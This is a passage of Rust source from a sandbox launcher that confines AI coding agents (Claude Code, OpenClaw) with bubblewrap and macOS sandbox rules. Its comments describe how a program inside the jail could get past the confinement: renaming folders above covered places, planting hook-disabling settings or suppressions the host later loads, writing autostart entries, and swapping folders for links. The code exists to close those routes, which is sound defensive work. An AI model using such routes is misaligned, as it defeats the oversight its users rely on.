        .is_some_and(|wt| below(&wt.git_dir) || below(&wt.common_dir))
    {
        Some(PinRoot::Worktree)
    } else if below(&input.args.project) {
        Some(PinRoot::Project)
    } else {
        None
    }
}

/// PURE. A profile's read-only paths that [`read_only_in_the_work`] puts
/// at `root` (`None`: laid before the project).
fn read_only_at(input: &JailInputs, root: Option<PinRoot>) -> Vec<PathBuf> {
    input
        .args
        .extra_ro
        .iter()
        .filter(|path| read_only_in_the_work(input, path) == root)
        .cloned()
        .collect()
}

/// PURE. Linux: every folder between the home (or the top of whatever bind
/// shows it) and a place the jail covers that the host reaches by name,
/// that a program in the jail could rename, each bound onto itself so it is
/// a mount point. A mount moves with the folder it is in: a program in the
/// jail that renamed a folder above a covered place (`~/.config/keys`
/// above `~/.config/keys/ssh`, where `~/.ssh` leads; `~/.local/state`
/// above the launcher's records; `~/.cache/work`, above a project in it
/// that a link leads into) took the cover away with it, made a folder of
/// its own at the old name, and the host's link, or the launcher, read
/// there. Linux refuses to rename or remove a mount point. A folder is
/// looked at as the jail shows it, by the last bind laid over it: one the
/// jail writes is pinned, one a read-only bind shows cannot be renamed, a
/// bind is a mount point already (and the folder above it is still looked
/// at, since a rename there would take that mount away too), and a folder
/// of the jail's own ends the way. Only the places the host reaches by
/// name: InnerWarden's folder where it leads and wherever the jail shows
/// it, the launcher's records (`--identity`), the profile's hidden home
/// paths, every `deny_read` cover, every place a hidden dotdir or a
/// `deny_read` path is covered at through a link (`linked_masks`), and the
/// profile's read-only paths. In every common layout there is none but the
/// records' folders.
pub fn linux_pins(input: &JailInputs) -> Vec<(PinRoot, PathBuf)> {
    // In the order the jail lays them ([`build_linux_jail`]): a later one
    // over a folder is what the jail shows there.
    let mut binds: Vec<(Shows, PathBuf)> = LINUX_SYSTEM_SHOWN
        .iter()
        .map(|path| (Shows::ReadOnly, PathBuf::from(path)))
        .collect();
    binds.extend(["/tmp", "/run"].map(|path| (Shows::Own, PathBuf::from(path))));
    binds.push((Shows::Own, input.home.clone()));
    binds.extend(
        DOTDIR_RW
            .iter()
            .filter(|name| !DOTDIR_DENY.contains(name))
            .map(|name| input.home.join(name))
            .filter(|path| input.exists(path))
            .map(|path| (Shows::Writable(PinRoot::Home), path)),
    );
    let read_only = DOTFILE_RO
        .iter()
        .map(|name| input.home.join(name))
        .filter(|path| input.exists(path))
        .chain(
            input
                .agent_binary
                .iter()
                .flat_map(|bin| [bin.link.clone(), bin.target_dir.clone()]),
        )
        .chain(std::iter::once(input.iw_binary.clone()))
        .chain(read_only_at(input, None));
    binds.extend(read_only.map(|path| (Shows::ReadOnly, path)));
    binds.push((
        Shows::Writable(PinRoot::Project),
        input.args.project.clone(),
    ));
    binds.extend(
        read_only_at(input, Some(PinRoot::Project))
            .into_iter()
            .map(|path| (Shows::ReadOnly, path)),
    );
    if let Some(worktree) = &input.worktree {
        for dir in [&worktree.git_dir, &worktree.common_dir] {
            binds.push((Shows::Writable(PinRoot::Worktree), dir.clone()));
        }
    }
    binds.extend(
        read_only_at(input, Some(PinRoot::Worktree))
            .into_iter()
            .map(|path| (Shows::ReadOnly, path)),
    );
    let shown_by = |folder: &Path| {
        binds
            .iter()
            .rev()
            .find(|(_, bind)| folder.starts_with(bind))
    };
    let mut places: Vec<&Path> = vec![input.iw_config_real.as_path()];
    places.extend(input.iw_config_shown.iter().map(PathBuf::as_path));
    // The launcher's records folder: hidden in an identified jail,
    // read-only in a plain one; and where a plain jail keeps Claude Code's
    // settings file of each project, covered.
    places.extend(input.records_dirs.iter().map(PathBuf::as_path));
    // The folders the session runs from on its own, read-only: a rename of
    // `~/.config/systemd` or `~/.local/share` took that bind away with
    // it, and the jail made a folder of its own at the name.
    places.extend(
        input
            .autostart_dirs
            .iter()
            .chain(&input.user_bin_dirs)
            .chain(&input.autostart_files)
            .map(PathBuf::as_path),
    );
    if let Some(claude) = &input.project_claude {
        places.extend(claude.covered.iter().map(PathBuf::as_path));
    }
    places.extend(input.hide_paths.iter().map(|hidden| hidden.abs.as_path()));
    places.extend(input.linked_masks.iter().map(|mask| mask.abs.as_path()));
    // Every `deny_read` cover, as macOS takes them: one a link leads to in
    // a home folder the jail binds (`proj/.env` a link to
    // `~/.config/app/secrets.env`) is covered there, and a rename of
    // `~/.config/app` took that cover away and let the jail put a file of
    // its own at the name the host's link reads.
    places.extend(input.deny_paths.iter().map(|denied| denied.abs.as_path()));
    // A profile's read-only path: a rename of a folder above it took the
    // read-only bind away with it, and the host's programs then found a
    // folder of the jail's at its name.
    places.extend(input.args.extra_ro.iter().map(PathBuf::as_path));
    // A place is walked by its spelling, so only a plain one: above a
    // place spelled through `..`, `<home>/.local/state/../..` is the home
    // itself, and a pin there would bind the host's home over the jail's
    // own. Every place is plain ([`launch::records_dir`]); this keeps a
    // later one from undoing the home's cover. Nor is the home, or a folder
    // above it, ever pinned.
    let plain = |path: &Path| {
        path.components().all(|step| {
            matches!(
                step,
                std::path::Component::RootDir | std::path::Component::Normal(_)
            )
        })
    };
    let mut pins: Vec<(PinRoot, PathBuf)> = Vec::new();
    for place in places.into_iter().filter(|place| plain(place)) {
        for folder in place.ancestors().skip(1) {
            if input.home.starts_with(folder) {
                break;
            }
            let Some((shows, bind)) = shown_by(folder) else {
                break;
            };
            match shows {
                Shows::Own => break,
                // A bind is a mount point of its own; a read-only folder
                // cannot be renamed. The folders above are still looked at.
                _ if bind == folder => {}
                Shows::ReadOnly => {}
                Shows::Writable(kind) => {
                    if !pins.iter().any(|(_, seen)| seen == folder) {
                        pins.push((*kind, folder.to_path_buf()));
                    }
                }
            }
        }
    }
    // A folder before the folders in it: a later bind of a folder would
    // cover the pins below it.
    pins.sort_by_key(|(_, folder)| folder.components().count());
    pins
}

/// The descriptor the launcher opened to bind `place` from
/// ([`JailInputs::bind_fds`]), if it opened one.
fn held_fd(input: &JailInputs, place: &Path) -> Option<i32> {
    input
        .bind_fds
        .iter()
        .find(|(at, _)| at == place)
        .map(|(_, fd)| *fd)
}

/// PURE. Linux: each place the real run binds from a descriptor where bwrap
/// takes one ([`JailInputs::bind_fds`]): every folder the jail pins
/// ([`linux_pins`]), as `(the place, its host folder by name, false)`; a
/// worktree's git folder and its repository, as `(the folder, the folder,
/// true)`; and every read-only path of the profile, as `(where the jail
/// lays it, the host folder it led to, true)`. The launcher opens each host
/// folder with no link a program in a jail can change followed; a
/// worktree's folder, and a read-only path's, must still be where it led,
/// with no link on the way.
pub fn places_bound_from_descriptors(input: &JailInputs) -> Vec<(PathBuf, PathBuf, bool)> {
    let mut out: Vec<(PathBuf, PathBuf, bool)> = linux_pins(input)
        .into_iter()
        .map(|(_, folder)| (folder.clone(), folder, false))
        .collect();
    if let Some(worktree) = &input.worktree {
        for dir in [&worktree.git_dir, &worktree.common_dir] {
            match out.iter_mut().find(|(at, _, _)| at == dir) {
                Some(seen) => seen.2 = true,
                None => out.push((dir.clone(), dir.clone(), true)),
            }
        }
    }
    for dest in &input.args.extra_ro {
        if !out.iter().any(|(at, _, _)| at == dest) {
            out.push((
                dest.clone(),
                extra_ro_source(&input.args, dest).to_path_buf(),
                true,
            ));
        }
    }
    if input.record_channel.is_some() {
        let record = jail_graph_dir(&input.args.project);
        if !out.iter().any(|(at, _, _)| *at == record) {
            out.push((record.clone(), record, true));
        }
    }
    out
}

/// What a Linux dry run says where the real run binds places from
/// descriptors ([`places_bound_from_descriptors`]).
pub const FROM_DESCRIPTORS_SAID: &str = "the real run binds each folder pinned in place, a \
     worktree's git folders and each read-only path of the profile from a descriptor (--bind-fd, \
     --ro-bind-fd) it opens just before bwrap starts, following no link a program in a jail can \
     change; below each is named by its host folder";

/// PURE. Whether bwrap's `--help` (its output, `help`) lists the options
/// that bind a place from a descriptor.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub fn help_binds_fds(help: &[u8]) -> bool {
    let help = String::from_utf8_lossy(help);
    help.contains("--ro-bind-fd") && help.contains("--bind-fd")
}

/// Said where a place the jail binds from a descriptor cannot be opened as
/// the launcher found it ([`places_bound_from_descriptors`]): the launch
/// stops.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub fn held_place_changed(place: &Path, why: &str) -> String {
    format!(
        "{} changed since the launcher looked at it ({why}): a program in a jail may have put \
         a link on its way, so the jail does not start; look at that path, and start the jail \
         again",
        printable(place)
    )
}

/// The home folders the macOS sandbox lets the jail write.
/// Never `.claude`: the jail writes a folder of its own instead
/// ([`ProjectClaude`]).
const MACOS_HOME_WRITABLE: &[&str] = &[".cache", ".local", ".cargo", ".npm", ".rustup", ".config"];

/// PURE. macOS: the project, and every folder above a place the sandbox
/// denies that the sandbox lets the jail write, each to be denied writing
/// as itself. The sandbox denies by path, and lets a program in the jail
/// rename a folder it may write, and what was denied under it is not
/// denied at the new name: a program that moved `~/.config` away read
/// InnerWarden's model key, one that moved the project (or a folder
/// between the project and a `deny_read` path) read the secret, and one
/// that put a link of its own at `~/.config` had the host's guard read the
/// suppressions it planted there. The same for a folder above where a link
/// leads a hidden dotdir (`~/.config/keys` above `~/.config/keys/ssh`,
/// where `~/.ssh` leads): the host's link led to a folder of the jail's.
/// Keeping the folder itself in place, never what is in it
/// ([`macos_pin_rule`]), closes that rename and removal; the jail still
/// writes in it. The places: InnerWarden's folder as named and where it
/// leads, every `deny_read` path, every hidden home path as named and as
/// it resolves, where a link leads a dotdir the sandbox denies, and a
/// profile's read-only paths. In
/// every layout that is `~/.config` and the project at least, and the
/// launcher makes each that is not there yet before the sandbox starts, so
/// the jail never has to, and says so.
///
/// Each link on the way to a hidden home path (`hide_links`) is kept in
/// place too, as itself, with the folders above it: the host's programs
/// reach that path by name, through the link, and a link further down a
/// chain (`~/.local/a`, for `~/.cache/git` a link to `~/.local/a/git` and
/// `~/.local/a` a link to `~/.local/b`) is above neither the path as named
/// nor where it leads. A program in the jail removed it, made
/// `~/.local/a/git/credential` a folder of its own, and the host's git then
/// kept its credential cache there, at `~/.cache/git/credential` (measured
/// on macOS). The rule holds a link where it is as it holds a folder: no
/// removal, no rename away, nothing renamed or linked onto its name.
pub fn macos_pins(input: &JailInputs) -> Vec<PathBuf> {
    let mut writable: Vec<PathBuf> = vec![input.args.project.clone()];
    if let Some(worktree) = &input.worktree {
        writable.push(worktree.git_dir.clone());
        writable.push(worktree.common_dir.clone());
    }
    writable.extend(MACOS_HOME_WRITABLE.iter().map(|name| input.home.join(name)));
    writable.extend(MACOS_WRITABLE.iter().map(PathBuf::from));
    writable.push(input.tmpdir.clone());
    writable.push(input.home.join("Library/Caches"));
    let iw_named = input.iw_config_dir();
    let mut places: Vec<PathBuf> = vec![iw_named.clone()];
    if input.iw_config_real != iw_named && !input.iw_config_left {
        places.push(input.iw_config_real.clone());
    }
    places.extend(input.deny_paths.iter().map(|denied| denied.abs.clone()));
    places.extend(input.records_dirs.iter().cloned());
    places.extend(input.claude_views.iter().cloned());
    places.extend(macos_hook_cli_denies(input).unwrap_or_default());
    if let Some(claude) = &input.project_claude {
        writable.push(claude.source.clone());
        places.extend(
            CLAUDE_GUARD_SETTINGS
                .iter()
                .map(|name| claude_copy_of(&claude.source, &input.home.join(name))),
        );
    }
    places.extend(
        input
            .linked_denies
            .iter()
            .chain(&input.hide_denies)
            .chain(&input.args.extra_ro)
            .cloned(),
    );
    let mut pins: Vec<PathBuf> = vec![input.args.project.clone()];
    let mut keep = |folder: &Path| {
        if writable.iter().any(|w| folder.starts_with(w)) && !pins.iter().any(|p| p == folder) {
            pins.push(folder.to_path_buf());
        }
    };
    for place in &places {
        place.ancestors().skip(1).for_each(&mut keep);
    }
    // A link itself, and every folder above it: on the way to a hidden home
    // path, and on the way to a profile's read-only path (`~/.local/share/
    // claude/versions` a link: the jail denies writing where it leads, and
    // the link stays where the host's programs follow it).
    for link in input.hide_links.iter().chain(&input.args.extra_ro_links) {
        link.ancestors().for_each(&mut keep);
    }
    pins.sort_by_key(|folder| folder.components().count());
    pins
}

/// PURE. The macOS sandbox rule that keeps one folder (or link) of
/// [`macos_pins`] in place: it refuses only removing the folder's own entry (a rename away, a
/// removal, a swap) and making an entry at its name (a rename or a link
/// onto it), measured on macOS. Nothing else of writing: a program in the
/// jail still writes in the folder, finds it writable (`access(W_OK)`,
/// `[ -w . ]`, the check `create-next-app` makes) and sets its mode and
/// times (`rsync -a`, `cp -a`, `tar -x` into it). A rule on all of writing
/// (`file-write*`) refused those too.
pub fn macos_pin_rule(folder: &Path) -> String {
    format!(
        "(deny file-write-unlink file-write-create (literal \"{}\"))\n",
        sbpl_escape(&folder.to_string_lossy())
    )
}

/// Build the ordered bwrap argument vector. Order is load-bearing (bwrap is
/// last-wins): system RO → dev/proc/tmpfs → HOME tmpfs → dotdir re-binds → their
/// pins ([`linux_pins`]) → shadow innerwarden → Claude Code's settings file
/// (`--identity` only) → binary binds → the profile's read-only paths →
/// project (late) → its pins → the read-only paths inside it → worktree →
/// its pins → the read-only paths inside it → Claude Code's folders of its runs
/// (`--identity` only) → nested secret masks → every other place the jail
/// shows a hidden place a link leads somewhere else (`linked_masks`) →
/// the host's key and the launch record (`--identity` only) → namespaces and the
/// seccomp filter (an identified jail's comes first of all instead) → child.
/// `DOTDIR_DENY`
/// entries are never emitted, so they vanish under the HOME tmpfs.
/// PURE. The mounts a Linux jail makes read-only at its end so the
/// person's `~/.config` is: the home's `~/.config`, where the jail binds it,
/// and each folder in it the jail pinned (`pins`, [`linux_pins`]), the
/// deepest last. Empty where the home has no `~/.config`.
pub fn config_read_only(input: &JailInputs, pins: &[(PinRoot, PathBuf)]) -> Vec<PathBuf> {
    let config = input.home.join(".config");
    if !input.exists(&config) {
        return Vec::new();
    }
    let mut folders = vec![config.clone()];
    for (root, folder) in pins {
        if *root == PinRoot::Home && folder.starts_with(&config) && !folders.contains(folder) {
            folders.push(folder.clone());
        }
    }
    folders
}

pub fn build_linux_jail(input: &JailInputs) -> Result<LinuxJailPlan, ContainError> {
    validate_jail_inputs(input)?;
    let pins = linux_pins(input);
    // A pin from the descriptor the launcher opened, where it opened one
    // ([`JailInputs::bind_fds`]); by name otherwise, as before.
    let pins_of = |kind: PinRoot| -> Vec<String> {
        pins.iter()
            .filter(|(root, _)| *root == kind)
            .flat_map(|(_, folder)| {
                let named = folder.to_string_lossy().to_string();
                match held_fd(input, folder) {
                    Some(fd) => ["--bind-fd".to_string(), fd.to_string(), named],
                    None => ["--bind".to_string(), named.clone(), named],
                }
            })
            .collect()
    };
    // InnerWarden's own folder kept as a link: no mount pins a link, and a
    // program in the jail could replace it on the host.
    if input.iw_config_link {
        return Err(iw_folder_link_refused(
            &input.iw_config_dir(),
            &input.iw_config_real,
        ));
    }
    let home = input.home.to_string_lossy().to_string();
    let mut a: Vec<String> = Vec::new();
    let mut push = |args: &[&str]| a.extend(args.iter().map(|s| s.to_string()));

    // --- the seccomp filter, FIRST in an identified jail. bwrap takes it
    // wherever it stands among its options and applies it just before the
    // command runs, so its place changes nothing of the jail. Laid first,
    // a reader of the jail's command line that knows only the options of
    // an older bubblewrap, and stops at the first one it does not know,
    // still finds it: laid after the folders bound from a descriptor
    // (`--bind-fd`, `--ro-bind-fd`, bubblewrap 0.10.0 and its backports),
    // the jail read as one without a filter. A plain jail keeps it after
    // the namespaces, as before. ---
    if let (true, Some(fd)) = (input.args.identity, input.seccomp_fd) {
        push(&[SECCOMP_OPTION, &fd.to_string()]);
    }

    // --- system dirs (read-only) ---
    push(&["--ro-bind", "/usr", "/usr"]);
    push(&["--ro-bind", "/etc", "/etc"]);
    push(&["--ro-bind", "/sys", "/sys"]);
    if input.usr_merged {
        push(&["--symlink", "usr/bin", "/bin"]);
        push(&["--symlink", "usr/lib", "/lib"]);
        push(&["--symlink", "usr/lib64", "/lib64"]);
        push(&["--symlink", "usr/sbin", "/sbin"]);
    } else {
        // `--ro-bind-try`: skip a top-level dir that doesn't exist (e.g. no /lib64
        // on a 32-bit or non-standard layout) instead of aborting bwrap.
        for d in ["/bin", "/lib", "/lib64", "/sbin"] {
            push(&["--ro-bind-try", d, d]);
        }
    }

    // --- synthetic devices / fs ---
    push(&["--dev", "/dev"]);
    push(&["--proc", "/proc"]);
    push(&["--tmpfs", "/tmp"]);
    push(&["--tmpfs", "/run"]);
    // Where `/etc/resolv.conf` is a link into `/run` (systemd-resolved), the
    // file it names, alone, read-only at its own place (or the folder of
    // resolver data alone that holds it, `launch::resolv_conf_bind`): the
    // host's name resolution keeps working in the jail and the rest of the
    // host's `/run`, its sockets included, stays out. Never a file of the
    // jail's own: the jail resolves names exactly as the host does.
    if let Some(target) = &input.resolv_conf {
        let target = target.to_string_lossy().to_string();
        push(&["--ro-bind-try", &target, &target]);
    }

    // --- HOME: tmpfs, then selective re-bind of what exists ---
    push(&["--tmpfs", &home]);
    for name in DOTDIR_RW {
        // Belt-and-suspenders: a secret dir can never be re-bound even if it were
        // mistakenly added to DOTDIR_RW.
        if DOTDIR_DENY.contains(name) {
            continue;
        }
        let p = input.home.join(name);
        if input.exists(&p) {
            let s = p.to_string_lossy().to_string();
            push(&["--bind", &s, &s]);
        }
    }
    // Each folder in them that the jail writes between the home and a
    // place the host reaches by name, a mount point of its own
    // ([`linux_pins`]): never renamed away from under its cover. That is
    // also a folder above an inner bind (`~/.cache/work` above a project in
    // it). None in a common layout of a plain jail; an identified jail pins
    // its records' folders here.
    let home_pins = pins_of(PinRoot::Home);
    push(&home_pins.iter().map(String::as_str).collect::<Vec<_>>());
    // Shadow the InnerWarden secret dir IMMEDIATELY after the `.config` bind
    // (last-wins). The 0600 llm-key is now absent inside the jail. Shadow BOTH the
    // nominal path and its symlink-resolved real path (a symlinked ~/.config would
    // otherwise leave the real dir reachable). The dir as named is never a
    // link here: such a launch was refused above.
    let iw_cfg = input.iw_config_dir().to_string_lossy().to_string();
    let iw_cfg_real = input.iw_config_real.to_string_lossy().to_string();
    push(&["--tmpfs", &iw_cfg]);
    if iw_cfg_real != iw_cfg {
        push(&["--tmpfs", &iw_cfg_real]);
    }
    // And at every other place a home folder the jail binds shows it
    // (`~/.config` a link into a `~/.cache` that leads off the home).
    for view in &input.iw_config_shown {
        push(&["--tmpfs", &view.to_string_lossy()]);
    }

    for name in DOTFILE_RO {
        let p = input.home.join(name);
        if input.exists(&p) {
            let s = p.to_string_lossy().to_string();
            push(&["--ro-bind", &s, &s]);
        }
    }
    // DOTDIR_DENY entries are intentionally NOT emitted here (asserted by tests),
    // so they stay invisible under the HOME tmpfs.

    // --- Claude Code's settings file. The jail's home is an empty folder
    // of its own, so the file Claude Code keeps in it, `~/.claude.json`, is
    // a link into the jail's own `~/.claude` ([`ProjectClaude`], bound
    // below), where Claude Code writes through it (a temporary file beside
    // the target, then a rename in that folder). The person's own
    // `~/.claude.json` is never shown. Not where a hidden or denied path,
    // or a profile's read-only path, covers it or `~/.claude.json`. ---
    if input.project_claude.is_some() {
        let kept = input.home.join(CLAUDE_SETTINGS_KEPT);
        let link = input.home.join(CLAUDE_SETTINGS);
        // A profile's hidden home path names the place in the jail too
        // (`~/.claude/.claude.json`, a place the host's folder had): no
        // link leads there, though the jail's own folder holds it.
        let covered = input
            .hide_paths
            .iter()
            .chain(&input.deny_paths)
            .map(|hidden| hidden.abs.as_path())
            .chain(input.args.hide_home.iter().map(PathBuf::as_path))
            .chain(input.args.extra_ro.iter().map(PathBuf::as_path))
            .any(|other| paths_overlap(other, &kept) || paths_overlap(other, &link));
        if !covered {
            push(&[
                "--symlink",
                &kept.to_string_lossy(),
                &link.to_string_lossy(),
            ]);
        }
    }

    // --- agent + guard binaries reachable after HOME tmpfs ---
    if let Some(bin) = &input.agent_binary {
        for p in [&bin.link, &bin.target_dir] {
            let s = p.to_string_lossy().to_string();
            push(&["--ro-bind", &s, &s]);
        }
    }
    // A launcher under `/usr` is shown already, read-only and as it is now:
    // bound on its own, the jail kept the file it started with, and after
    // an upgrade replaced it the hook in a running jail ran the old one.
    // By its steps alone (the launcher's path is the resolved one,
    // [`crate::contain_io`]): `/usr/../home/x` is no file under `/usr`.
    if !(plain_absolute(&input.iw_binary) && input.iw_binary.starts_with("/usr")) {
        let iw = input.iw_binary.to_string_lossy().to_string();
        push(&["--ro-bind", &iw, &iw]);
    }

    // --- extra read-only paths (a jail profile's `extra_ro`), before the
    // project and before the protected masks are re-applied, so neither can
    // be undone by them. `-try`: a path that is gone is skipped. Empty unless
    // a profile named some, so a jail without one is what it was. One inside
    // the project or a worktree's folder is laid right after that folder's
    // bind instead, or the bind would cover it ([`read_only_in_the_work`]).
    // Each is laid from the host folder the path led to
    // ([`ContainArgs::extra_ro_sources`]), and in the real run from the
    // descriptor the launcher opened ([`JailInputs::bind_fds`]). ---
    let read_only_binds = |root: Option<PinRoot>| -> Vec<String> {
        read_only_at(input, root)
            .iter()
            .flat_map(|dest| {
                let at = dest.to_string_lossy().to_string();
                match held_fd(input, dest) {
                    Some(fd) => ["--ro-bind-fd".to_string(), fd.to_string(), at],
                    None => [
                        "--ro-bind-try".to_string(),
                        extra_ro_source(&input.args, dest)
                            .to_string_lossy()
                            .to_string(),
                        at,
                    ],
                }
            })
            .collect()
    };
    let outer_read_only = read_only_binds(None);
    push(
        &outer_read_only
            .iter()
            .map(String::as_str)
            .collect::<Vec<_>>(),
    );

    // --- project (rw, same path), LATE so it wins over the HOME tmpfs ---
    let proj = input.args.project.to_string_lossy().to_string();
    push(&["--bind", &proj, &proj]);
    push(&["--chdir", &proj]);
    // The pins in the project ([`linux_pins`]): the folders above a cover
    // in it (a dotdir a link leads into it, a `--deny-read` path two
    // folders down) or above a read-only path in it.
    let project_pins = pins_of(PinRoot::Project);
    push(&project_pins.iter().map(String::as_str).collect::<Vec<_>>());
    // The project's record folder, read-only, where the launcher keeps the
    // record ([`JailInputs::record_channel`]): a mount point of its own, so
    // a program in the jail can neither write in it nor remove, rename or
    // replace it. In the real run from the descriptor the launcher opened
    // just before bwrap starts.
    if input.record_channel.is_some() {
        let record = jail_graph_dir(&input.args.project);
        let at = record.to_string_lossy().to_string();
        match held_fd(input, &record) {
            Some(fd) => push(&["--ro-bind-fd", &fd.to_string(), &at]),
            None => push(&["--ro-bind", &at, &at]),
        }
    }
    let project_read_only = read_only_binds(Some(PinRoot::Project));
    push(
        &project_read_only
            .iter()
            .map(String::as_str)
            .collect::<Vec<_>>(),
    );
    // --- the project's own Claude Code settings (`.claude`) and MCP
    // servers (`.mcp.json`), read-only where they are there: the host's
    // Claude Code loads them when it opens the project, so what a program
    // in the jail wrote there (hooks off, a server, every project server
    // on) reached the host. Where they are not there, the launcher checks
    // what appears ([`PROJECT_GUARD_NAMES`]). ---
    for path in &input.project_guard_files {
        let at = path.to_string_lossy().to_string();
        push(&["--ro-bind", &at, &at]);
    }

    // --- git worktree admin dirs, AFTER the project bind; in the real run
    // from the descriptor the launcher opened just before bwrap starts
    // ([`JailInputs::bind_fds`]), so a folder on the way swapped for a link
    // since the launcher looked is never what the jail binds ---
    if let Some(wt) = &input.worktree {
        for p in [&wt.git_dir, &wt.common_dir] {
            let s = p.to_string_lossy().to_string();
            match held_fd(input, p) {
                Some(fd) => push(&["--bind-fd", &fd.to_string(), &s]),
                None => push(&["--bind", &s, &s]),
            }
        }
    }
    let worktree_pins = pins_of(PinRoot::Worktree);
    push(&worktree_pins.iter().map(String::as_str).collect::<Vec<_>>());
    let worktree_read_only = read_only_binds(Some(PinRoot::Worktree));
    push(
        &worktree_read_only
            .iter()
            .map(String::as_str)
            .collect::<Vec<_>>(),
    );

    // Defense in depth: writable project/worktree mounts are deliberately late,
    // so re-apply every protected mask after them. Validation above should make
    // overlap impossible; this final last-wins layer keeps secrets hidden if a
    // future writable bind is added without the corresponding validation.
    for path in protected_host_paths(input) {
        let dest = path.to_string_lossy().to_string();
        push(&["--tmpfs", &dest]);
    }

    // --- the launcher's records directory, hidden (`--identity` only). It is
    // under the home's `.local`, which the agent may write, and it holds the
    // record the launcher keeps of every instance. After every writable bind,
    // so none of them brings it back. ---
    if input.args.identity {
        for dir in &input.records_dirs {
            let dest = dir.to_string_lossy().to_string();
            push(&["--tmpfs", &dest]);
        }
    } else {
        // --- read-only in a plain jail: the host's dashboard and agents
        // read the records there, so a program in the jail must not plant
        // one. Only the launcher writes them, outside the jail. ---
        // `-try`: the real run makes the folder first
        // ([`crate::contain_io`]'s `with_plain_state_made`); one it could
        // not make is said there.
        for dir in &input.records_dirs {
            let dest = dir.to_string_lossy().to_string();
            push(&["--ro-bind-try", &dest, &dest]);
        }
    }
    // --- the home folders the person's session runs from on its own at
    // the next login ([`AUTOSTART_PLACES`]), read-only, after every
    // writable bind of the home and the project, so none of them brings
    // one back: an autostart entry, a systemd user unit or a login
    // environment written there ran as the person, outside the jail. Never
    // `-try`: the launcher made each one, and bwrap stops on one gone
    // since. Each folder above one is pinned ([`linux_pins`]). ---
    for dir in input
        .autostart_dirs
        .iter()
        .chain(&input.user_bin_dirs)
        .chain(&input.autostart_files)
    {
        let dest = dir.to_string_lossy().to_string();
        push(&["--ro-bind", &dest, &dest]);
    }
    // --- Claude Code's `~/.claude` in the jail: never the host's, which
    // carries the settings that wire the guard's hook (and was covered with
    // an empty folder above, at every place the jail shows it). Every
    // project's folder of the launcher's is under an empty folder, and this
    // project's own is the jail's `~/.claude`, writable
    // ([`ProjectClaude`]): Claude Code keeps its sessions, its projects and
    // its settings file there, and they never reach the host's. Claude
    // Code's settings in it are the launcher's copies of the person's,
    // read-only over themselves (an empty one where the person has none,
    // so a program in the jail cannot make one); the person's instructions,
    // agents, commands, skills, plugins, local install and every file a
    // hook there runs, read-only from the host's. Each run lists its
    // sessions and its backups in an empty folder of its own: two jails of
    // one project at once never write the same session file. ---
    if let Some(claude) = &input.project_claude {
        for dir in &claude.covered {
            push(&["--tmpfs", &dir.to_string_lossy()]);
        }
        let own = input.home.join(CLAUDE_DIR);
        let own_at = own.to_string_lossy().to_string();
        push(&["--bind", &claude.source.to_string_lossy(), &own_at]);
        for name in CLAUDE_RUN_FOLDERS {
            push(&["--tmpfs", &own.join(name).to_string_lossy()]);
        }
        for name in CLAUDE_GUARD_SETTINGS {
            let at = input.home.join(name);
            let copy = claude_copy_of(&claude.source, &at);
            push(&["--ro-bind", &copy.to_string_lossy(), &at.to_string_lossy()]);
        }
        let shared = CLAUDE_READ_ONLY_SHARED
            .iter()
            .map(|name| (input.claude_host_dir.join(name), own.join(name)))
            .chain(
                input
                    .claude_hook_files
                    .iter()
                    .map(|file| (file.clone(), file.clone())),
            );
        for (from, at) in shared {
            push(&[
                "--ro-bind-try",
                &from.to_string_lossy(),
                &at.to_string_lossy(),
            ]);
        }
        // `CLAUDE_CONFIG_DIR` handed in names the person's folder: in the
        // jail it names the jail's own, as `~/.claude` does
        // (NEW-20261020-jail-config-dir-not-covered).
        if input.claude_host_dir != own {
            push(&["--setenv", CLAUDE_CONFIG_ENV, &own_at]);
        }
    }

    // --- OpenClaw's folder (`--agent openclaw`), writable, with what of it
    // wires the guard read-only over it ([`OPENCLAW_GUARD_PATHS`]), after
    // every writable bind, so nothing the jail writes covers them; a
    // profile's hidden home paths, after it, still hide what they name in it
    // (`.openclaw/credentials`). The jail shows no `/var` and an empty `/run`
    // and `/tmp`, so no socket of docker's or of an ssh agent; `SSH_AUTH_SOCK`
    // and the rest stay out of the environment ([`env_goes_in`]). ---
    if input.args.agent == OPENCLAW_AGENT {
        let dir = input.home.join(OPENCLAW_DIR);
        let at = dir.to_string_lossy().to_string();
        push(&["--bind", &at, &at]);
        for name in OPENCLAW_GUARD_PATHS {
            let path = dir.join(name).to_string_lossy().to_string();
            push(&["--ro-bind", &path, &path]);
        }
        // Each place it loads from found for this launch, read-only too,
        // by name, never with `-try`: the launcher made each one that was
        // not there, and bwrap stops on one gone since.
        for held in &input.args.openclaw_held {
            let path = held.to_string_lossy().to_string();
            push(&["--ro-bind", &path, &path]);
        }
    }

    // --- the home paths a jail profile hides that exist (`hide_home`),
    // after every writable bind, so none of them brings one back: a folder
    // under an empty tmpfs, a file under /dev/null. Empty unless a profile
    // names some. ---
    for hidden in &input.hide_paths {
        let dest = hidden.abs.to_string_lossy().to_string();
        if hidden.is_dir {
            push(&["--tmpfs", &dest]);
        } else {
            push(&["--ro-bind", "/dev/null", &dest]);
        }
    }

    // --- nested project-secret masks, AFTER the project bind (last-wins). The I/O
    // layer glob-expanded + statted `deny_read` into `deny_paths`. A DIRECTORY is
    // masked with a tmpfs; a FILE is masked by binding /dev/null over it - a tmpfs
    // over a file makes bwrap abort with ENOTDIR, which would break every project
    // that has a real `.env`. ---
    for d in &input.deny_paths {
        let dest = d.abs.to_string_lossy().to_string();
        if d.is_dir {
            push(&["--tmpfs", &dest]);
        } else {
            push(&["--ro-bind", "/dev/null", &dest]);
        }
    }

    // --- every other place the jail shows a place it hides that a link
    // leads somewhere else: a dotdir it never shows (`~/.ssh` a link to
    // `.config/ssh`, shown by the `.config` bind) or a `deny_read` path.
    // Covered like the place itself, after every other mount that can show
    // it. Empty in every common layout. ---
    for d in &input.linked_masks {
        let dest = d.abs.to_string_lossy().to_string();
        if d.is_dir {
            push(&["--tmpfs", &dest]);
        } else {
            push(&["--ro-bind", "/dev/null", &dest]);
        }
    }

    // --- the person's posture, read-only, at the posture file of the jail's
    // home, after every cover of InnerWarden's folder (the tmpfs above and
    // its re-application after the project), so none of them hides it. The
    // file is a mount point of its own: a program in the jail can neither
    // write it nor remove or replace it, so it cannot loosen what the hook
    // judges. The launcher's checked word, or an empty file (strict) where
    // it handed none. ---
    let posture = input
        .home
        .join(innerwarden_agent_guard::posture::POSTURE_FILE)
        .to_string_lossy()
        .to_string();
    match input.posture_fd {
        Some(fd) => push(&["--ro-bind-data", &fd.to_string(), &posture]),
        None => push(&["--ro-bind", "/dev/null", &posture]),
